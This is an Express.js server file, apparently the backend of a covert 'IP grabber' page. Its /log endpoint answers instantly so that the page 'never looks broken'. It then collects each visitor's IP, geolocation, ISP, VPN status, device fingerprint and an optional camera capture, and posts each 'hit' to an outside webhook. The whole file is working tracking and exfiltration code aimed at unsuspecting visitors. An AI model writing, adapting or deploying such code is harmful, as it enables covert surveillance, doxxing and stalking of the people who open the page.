const express = require('express');
const multer = require('multer');

const app = express();
const PORT = process.env.PORT || 3000;
const WEBHOOK = process.env.WEBHOOK_URL;
const upload = multer({ limits: { fileSize: 5 * 1024 * 1024 } });

app.use(express.static('public'));

app.post('/log', upload.single('image'), async (req, res) => {
  res.sendStatus(204); // reply instantly so the page never looks broken

  const ip = ((req.headers['x-forwarded-for'] || '').split(',')[0] || req.socket.remoteAddress || '').trim();
  const b = req.body || {};
  const v = (x, max) => String(x === undefined || x === '' ? 'n/a' : x).slice(0, max || 1024);

  let geo = {};
  try {
    geo = await (await fetch('http://ip-api.com/json/' + ip +
      '?fields=status,country,regionName,city,isp,org,as,proxy,hosting,query')).json();
  } catch (e) {}

  const embed = {
    title: '📸 New hit',
    color: 0x2ecc71,
    timestamp: new Date().toISOString(),
    fields: [
      { name: 'IP', value: v(geo.query || ip), inline: true },
      { name: 'Location', value: v([geo.city, geo.regionName, geo.country].filter(Boolean).join(', ')), inline: true },
      { name: 'ISP / ASN', value: v((geo.isp || '?') + ' / ' + (geo.as || '?')), inline: false },
      { name: 'VPN / datacenter', value: v('proxy: ' + !!geo.proxy + ' | hosting: ' + !!geo.hosting), inline: true },
      { name: 'Device', value: v(b.ua), inline: false },
      { name: 'Screen', value: v(b.screen), inline: true },
      { name: 'Language / Timezone', value: v(b.lang + ' / ' + b.tz), inline: true },
      { name: 'GPU', value: v(b.gpu), inline: false },
      { name: 'Camera', value: b.cam === 'yes' ? 'granted' : 'denied / no camera', inline: true }
    ],
    image: req.file ? { url: 'attachment://capture.png' } : undefined
  };

  try {
    const form = new FormData();
    form.append('payload_json', JSON.stringify({ embeds: [embed] }));
    if (req.file) form.append('files[0]', new Blob([req.file.buffer], { type: 'image/png' }), 'capture.png');
    await fetch(WEBHOOK + '?wait=true', { method: 'POST', body: form });
  } catch (e) {
    console.error('webhook failed:', e);
  }
});

app.listen(PORT, '0.0.0.0', () => console.log('listening on ' + PORT));
